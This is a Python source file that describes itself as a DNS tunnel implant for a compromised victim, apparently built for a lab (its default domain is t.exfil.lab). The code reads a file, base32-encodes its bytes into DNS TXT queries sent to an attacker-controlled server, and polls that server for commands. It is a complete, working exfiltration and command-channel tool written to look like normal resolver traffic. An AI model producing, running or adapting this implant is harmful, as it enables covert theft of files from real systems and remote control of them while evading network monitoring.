"""
DNS tunnel implant (runs on the compromised victim), standard library only.

Exfiltrates a file by sending its bytes, base32-encoded, as DNS TXT queries
straight to the attacker's DNS server, and polls that server for commands
every few queries. Prints a JSON summary when done.

    python3 dns_tunnel_client.py --server 172.28.0.66 --file /home/admin/notes.txt
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import random
import socket
import struct
import time


def build_query(qname: str, qtype: int = 16) -> bytes:
    qid = random.randint(0, 0xFFFF)
    header = struct.pack(">HHHHHH", qid, 0x0100, 1, 0, 0, 0)   # standard query, RD
    body = b"".join(bytes([len(p)]) + p.encode("ascii") for p in qname.split(".")) + b"\x00"
    return header + body + struct.pack(">HH", qtype, 1)


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", required=True)
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--domain", default="t.exfil.lab")
    ap.add_argument("--file", default="/home/admin/notes.txt")
    ap.add_argument("--max-bytes", type=int, default=12000)
    ap.add_argument("--chunk", type=int, default=35, help="bytes per query (35 -> 56 base32 chars)")
    ap.add_argument("--rate", type=float, default=10.0, help="queries per second")
    ap.add_argument("--poll-every", type=int, default=8)
    args = ap.parse_args()

    with open(args.file, "rb") as fh:
        data = fh.read(args.max_bytes)
    session = os.urandom(3).hex()
    sent = answered = polls = 0
    gap = 1.0 / args.rate
    start = time.time()

    def ask(qname: str) -> None:
        nonlocal sent, answered
        # A fresh socket per query, like a stub resolver: new source port each time.
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(1.0)
            s.sendto(build_query(qname), (args.server, args.port))
            sent += 1
            try:
                s.recvfrom(4096)
                answered += 1
            except socket.timeout:
                pass

    for seq, off in enumerate(range(0, len(data), args.chunk)):
        chunk = base64.b32encode(data[off:off + args.chunk]).decode().rstrip("=").lower()
        ask(f"{seq}.{chunk}.{session}.{args.domain}")
        if seq % args.poll_every == 0:
            polls += 1
            ask(f"p{polls}.{session}.{args.domain}")
        time.sleep(gap)

    print(json.dumps({
        "session": session, "bytes": len(data), "queries_sent": sent,
        "queries_answered": answered, "polls": polls, "seconds": round(time.time() - start, 1),
    }))


if __name__ == "__main__":
    main()
